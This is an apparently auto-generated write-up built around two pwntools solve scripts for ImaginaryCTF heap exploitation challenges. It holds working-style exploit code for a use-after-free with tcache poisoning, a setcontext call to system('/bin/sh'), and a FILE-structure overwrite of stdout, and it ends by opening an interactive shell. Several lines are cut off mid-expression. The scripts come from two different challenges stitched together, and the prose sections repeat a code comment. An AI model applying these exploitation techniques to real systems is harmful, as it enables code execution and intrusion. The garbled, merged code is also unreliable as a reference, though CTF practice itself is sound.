# challenge

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E577A9D5CC7208CD`
> Repository: ImaginaryCTF/ImaginaryCTF-2024-Challenges
> Original path: Pwn/hopper/challenge/solve.py
> Source: https://github.com/ImaginaryCTF/ImaginaryCTF-2024-Challenges/blob/21ea0e040638b953f5cc0efca1d900024899a7bc/Pwn/hopper/challenge/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `heap_exploitation`
**Platform:** ImaginaryCTF 2024 Challenges
**Difficulty:** 

## Description

conn = process() basically the clean function won't remove consecutive freed chunks so we get an UAF if we alloc things with -1 as the size

## Concept

conn = process() basically the clean function won't remove consecutive freed chunks so we get an UAF if we alloc things with -1 as the size

## Objective

Use the documented challenge script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- challenge
- binary_exploitation

## Tools

pwntools, gdb

## Phases

### analysis: Review the documented script

conn = process() basically the clean function won't remove consecutive freed chunks so we get an UAF if we alloc things with -1 as the size

**Expected:** The script's inputs and assumptions match the target.

### exploitation: challenge

Run the documented challenge script with challenge-specific values.

```python
from pwn import *
from setcontext32 import *

context.binary = elf = ELF("./vuln")
libc = ELF("./libc.so.6")
#conn = process()
conn = remote("{target_ip}", 1337)

def alloc(sz, content):
  conn.sendlineafter(b"> ", b"1")
  conn.sendlineafter(b"> ", str(sz).encode())
  if sz > 0:
    conn.sendlineafter(b"> ", content)
  else:
    conn.recvuntil(b"> ")

def free(idx):
  conn.sendlineafter(b"> ", b"2")
  conn.sendlineafter(b"> ", str(idx).encode())

def show(idx):
  conn.sendlineafter(b"> ", b"3")
  conn.sendlineafter(b"> ", str(idx).encode())

# basically the clean function won't remove consecutive freed chunks
# so we get an UAF if we alloc things with -1 as the size

alloc(-1, b"") # 0
alloc(-1, b"") # 1
alloc(0x360, b"snail") # 2
free(1) # will free 2

show(0) # will show 2
conn.recvuntil(b"data: ")
heap = (u64(conn.recv(5) + b"\0\0\0")>12)))
alloc(0x68, p64((heap+0x230) ^ ((heap+0x12d80)>>12)))

dest, pl = setcontext32(
             libc, rip=libc.sym["system"], rdi=libc.search(b"/bin/sh").__next__()
           )

alloc(0x68, b"snail")
alloc(0x68, b"snail")
alloc(0x68, p64(0) + p64(dest+0x400) + p64(0)*9 + p64(dest)) # this gets on top of tcache_perthread_struct, with a big size

alloc(0x408, pl[:0x400])
alloc(0x368, pl[0x400:])

# trigger
conn.sendline(b"2")

conn.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

gdb.attach(conn) conn = remote("{target_ip}", 1337)

**Expected:** The script's inputs and assumptions match the target.

### exploitation: challenge

Run the documented challenge script with challenge-specific values.

```python
from pwn import *

context.binary = elf = ELF("./vuln")
libc = ELF("./libc.so.6")
conn = process()
#gdb.attach(conn)
#conn = remote("{target_ip}", 1337)

def alloc(idx, size, content=b"aaa"):
  conn.sendlineafter(b">", b"1")
  conn.sendlineafter(b":", str(idx).encode())
  conn.sendlineafter(b":", str(size).encode())
  conn.sendlineafter(b":", content)

def free(idx):
  conn.sendlineafter(b">", b"2")
  conn.sendlineafter(b":", str(idx).encode())

def puts(idx):
  conn.sendlineafter(b">", b"3")
  conn.sendlineafter(b": ", str(idx).encode())
  return conn.recvline()

for i in range(7):
  alloc(i, 0x200)
alloc(7, 0x200)
alloc(8, 0x200)
alloc(9, 0x10)

for i in range(7):
  free(i)

heap = u64(puts(0)[:-1] + b"\0\0\0")  first of ropchain)
fake._wide_data = heap + 0x1390 # fake _wide_data
fake.unknown2 = p64(0)*2 + p64(libc.address + 0x21a7a0) + p64(0)*3
fake.vtable = wfile_overlow_vtable_ptr - 0x38

wfake = b"\0"*232 + p64(heap + 0x1390 + 240) # fake wide_data
wfake += b"\0"*112 + p64(call_gadget) # fake wide_vtable

alloc(11, 0x410, b"a"*512 + p64(0) + p64(0x111) + p64((stdout) ^ ((heap>>12)+1)))
alloc(12, 0x200, bytes(wfake)[8:])
alloc(13, 0x200, bytes(fake))

conn.sendline(b"flag.txt\0")

conn.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `ImaginaryCTF/ImaginaryCTF-2024-Challenges`
- Path: `Pwn/hopper/challenge/solve.py`
- Commit: `21ea0e040638b953f5cc0efca1d900024899a7bc`
- URL: https://github.com/ImaginaryCTF/ImaginaryCTF-2024-Challenges/blob/21ea0e040638b953f5cc0efca1d900024899a7bc/Pwn/hopper/challenge/solve.py
- Source: https://github.com/ImaginaryCTF/ImaginaryCTF-2023-Challenges/blob/4a1b779026c3b69a71bef1c8c29eb2e9f8dbee7e/Pwn/mailman/challenge/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
